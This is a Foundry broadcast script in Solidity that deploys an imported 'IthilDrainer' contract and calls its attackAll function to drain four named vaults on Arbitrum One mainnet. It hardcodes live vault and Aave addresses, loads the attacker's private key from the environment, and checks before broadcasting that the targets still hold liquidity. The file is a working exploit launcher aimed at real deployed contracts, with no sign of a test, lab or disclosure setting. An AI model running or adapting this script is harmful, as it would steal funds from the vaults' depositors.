// SPDX-License-Identifier: MIT
pragma solidity ^0.8.18;
import "forge-std/Script.sol";
import "./IthilDrainer.sol";

/// @notice Deploy IthilDrainer and execute the atomic four-vault drain on Arbitrum One.
/// Env: PRIVATE_KEY, RPC_URL (chain id 42161); ATTACK_VALUE_WEI optional (default 0.034 ETH).
contract BroadcastIthil is Script {
    address constant V1_USDT = 0x8b002cf7380403329627149aA3D730E633BF1D33;
    address constant V2_USDT = 0xc8d237311E9D7178b9DcadCE2F154053536B25C1;
    address constant V2_WETH = 0x695f4c97D3fa483654340eFFE257bfe9855efE34;
    address constant V2_WBTC = 0x597f2B7604e2B1CF001f2BCD882F75d53B1ea586;
    address constant V1_SERVICE = 0xb18865C919ADd78862D412AD253536d4C1C178Db;
    address constant V2_SERVICE = 0x85fAAf0Dfc4E2Fb09B242249bcb3E7944f007211;
    address constant AAVE_DATA = 0x243Aa95cAC2a25651eda86e80bEe66114413c43b;
    address constant USDT = 0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9;

    function run() external {
        require(block.chainid == 42161, "wrong chain: need Arbitrum One 42161");
        uint256 pk = vm.envUint("PRIVATE_KEY");
        uint256 value = vm.envOr("ATTACK_VALUE_WEI", uint256(0.034 ether));
        address payable attacker = payable(vm.addr(pk));
        require(attacker.balance >= value + 0.001 ether, "attacker needs >= attack value + 0.001 ETH for gas");

        // Live preflight: the four vaults must still have liquidity and Aave reserves active.
        require(IVaultD(V1_USDT).freeLiquidity() > 5_000_000, "V1 USDT room gone");
        require(IVaultD(V2_USDT).freeLiquidity() > 100, "V2 USDT room gone");
        require(IVaultD(V2_WETH).freeLiquidity() > 0, "V2 WETH room gone");
        require(IVaultD(V2_WBTC).freeLiquidity() > 0, "V2 WBTC room gone");
        require(IAaveServiceD(V1_SERVICE).minMargin(USDT) == 10_000_000, "V1 USDT margin changed");
        require(IAaveServiceD(V2_SERVICE).minMargin(USDT) == 10_000_000, "V2 USDT margin changed");
        (,,,,,,,, bool activeUsdt, bool frozenUsdt) = IAaveData(AAVE_DATA).getReserveConfigurationData(USDT);
        require(activeUsdt && !frozenUsdt, "USDT reserve not active");

        vm.startBroadcast(pk);
        IthilDrainer drainer = new IthilDrainer();
        drainer.attackAll{value: value}();
        vm.stopBroadcast();
    }
}

interface IAaveData {
    function getReserveConfigurationData(address asset)
        external
        view
        returns (uint256, uint256, uint256, uint256, uint256, bool, bool, bool, bool, bool);
}
